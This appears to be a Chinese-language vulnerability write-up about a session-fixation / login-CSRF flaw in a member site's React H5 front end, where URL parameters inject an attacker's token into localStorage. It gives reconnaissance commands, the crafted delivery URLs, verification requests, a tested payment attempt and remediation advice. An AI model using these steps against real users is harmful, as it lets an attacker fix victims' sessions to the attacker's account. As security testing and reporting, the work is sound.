# 会员站 H5 ?h5Platform=android&t= → localStorage token 零改写注入（会话固定 / 登录 CSRF）

## 1. 前置条件
- H5 端为 React SPA，自有私有信道前缀 `/xxxx/`（body/路径 AES 信封），请求头带 `X-API-TOKEN`、`X-API-SITE`。
- 前端把 `h5Platform=ios|android` 当作「由原生 App 壳带入登录态」的开关，并用 `t` 参数提供 token。
- 攻击者持有**自己**在该站点族的会员 token（正常注册/登录即可）。
- 受害者用移动端 UA 打开链接、能访问该 H5 域；**无需受害者输入任何凭据/验证码/授权点击**。

## 2. 静态确认（先定位汇点，避免盲打）
```bash
# 1) 首页内联脚本：租户硬编码
curl -s https://<H5_HOST>/ | grep -oE 'REACT_APP_X_API_SITE[^,;]*'

# 2) 主包：定位参数消费与写入
curl -s https://<H5_HOST>/ | grep -oE '/static/js/main\.[a-f0-9]+\.js'
curl -s https://<H5_HOST>/static/js/main.<hash>.js -o main.js
grep -oE '/h5Platform=(ios\|android)/i' main.js
grep -oE "getUrlParam\('(t|h5Platform)'\)" main.js
grep -oE "wm_cache_authToken" main.js
grep -oE "startsWith\('/crty'\).{0,80}URLSearchParams.{0,60}token" main.js
```
三个关键点：`h5Platform` 正则、`getUrlParam('t')` → `wm_cache_authToken`、`/crty` 路由下 `URLSearchParams.get('token')` → authToken。

## 3. 投递与判据（必须真实浏览器，curl 只看到 SPA 空壳）
```text
GET /?h5Platform=android&t=<ATTACKER_TOKEN> HTTP/1.1
Host: <H5_HOST>
User-Agent: <正常移动端 UA>
```
页面内判据：
```js
localStorage.getItem('wm_cache_authToken')
// -> {"expire":"","value":"<ATTACKER_TOKEN>"}   expire 为空 = 无时效、无旧会话比较
window._syswm_token === '<ATTACKER_TOKEN>'
location.href // -> https://<H5_HOST>/home
```

**关键一步：证明应用自身请求真的带上了该 token**（否则只是本地写入）
```text
POST https://<H5_HOST>/xxxx/<AES信封>          # 页面加载过程中应用自身发出的业务请求
  X-API-TOKEN: <ATTACKER_TOKEN>   # 长度应等于注入 token 长度（实测 96 hex）
  X-API-SITE: 1000
  -> HTTP 200
```

**身份自证**（用应用同款头，手工调一次）：
```text
POST /site/api/v1/user/member/info HTTP/1.1
Host: <H5_HOST>
X-API-CLIENT: web
X-API-VERSION: 1.0.0
X-API-XXX: <前端 bundle 硬编码常量，公开非凭据；同时是 AES 信道 key>
X-API-SITE: 1000
X-API-TOKEN: <ATTACKER_TOKEN>

-> {"code":6000,"data":{"id":<ATTACKER_UID>,"name":"...",...}}
```
返回的 `id` 就是 token 所属账号 → 当前会话身份被固定为攻击者。

## 4. 阴性对照（必做，排除误判）
```text
GET /?t=<ATTACKER_TOKEN> HTTP/1.1        # 去掉 h5Platform
```
预期：`localStorage['wm_cache_authToken'] === null`，应用自身请求头 `X-API-TOKEN` 长度为 0。
说明 `h5Platform` 是该写入路径的必要开关（模拟原生壳）。

## 5. 第二写入面：/crty
```text
GET /crty/?token=<ATTACKER_TOKEN> HTTP/1.1
```
预期：`localStorage['wm_cache_authToken']` 被写入（同样无 expire）。
用途：原生 App 深链/短链回调场景下的备用投递前缀，与首页路径共享同一键。

## 6. 影响力边界（实测）
同一 H5 构建硬编码租户 site=1000。尝试走资金面：
```text
POST /fd/api/v1/payment/pay
{"payType":"1006","payAmt":"11","depositName":"T"}
-> HTTP 200 {"data":{},"message":"为了保障您的账户安全，请您先绑定手机号再进行存款。","status_code":6315}
```
无 billNo、余额前后 0.00 → **本条止于账号身份固定，不构成本链的资金级 BUG**。换站/换租户需重新测支付闸门；不要用「已注入 token」推断资金可动。

## 7. 失败常见原因
1. 只发 curl 看响应体 → SPA 返回 200 空壳，判不了；必须真实浏览器看 localStorage 与 network。
2. 忘了 `h5Platform`（或 UA 不触发移动端分支）→ 参数根本不消费，误判「无漏洞」。
3. token 属于别的租户/已过期 → `member/info` 非 6000；先用本站正常登录拿新 token。
4. 看到 localStorage 有值就收工 → 无法区分「仅本地写入」与「真会话固定」；必须看应用自身 `/xxxx/` 请求头。
5. 用私有/无头环境改 UA 但仍命中 PC 分支 → 确认页面确实是 H5 bundle（`/static/js/main.*.js` 的 H5 版本）。

## 8. 加固建议（供报告措辞）
- 前端不应把 URL 参数直接当会话建立依据；如需支持 App 深链，应经一次性短期 code 与服务端交换，且校验 `state`/签名/source。
- 写入 `wm_cache_authToken` 前必须比较既有会话、拒绝覆盖、设置 expire，并在建立会话后清除 URL 参数。
- 服务端对 `X-API-TOKEN` 增加绑定设备/来源校验；`/crty` 深链 token 同样走一次性换发。
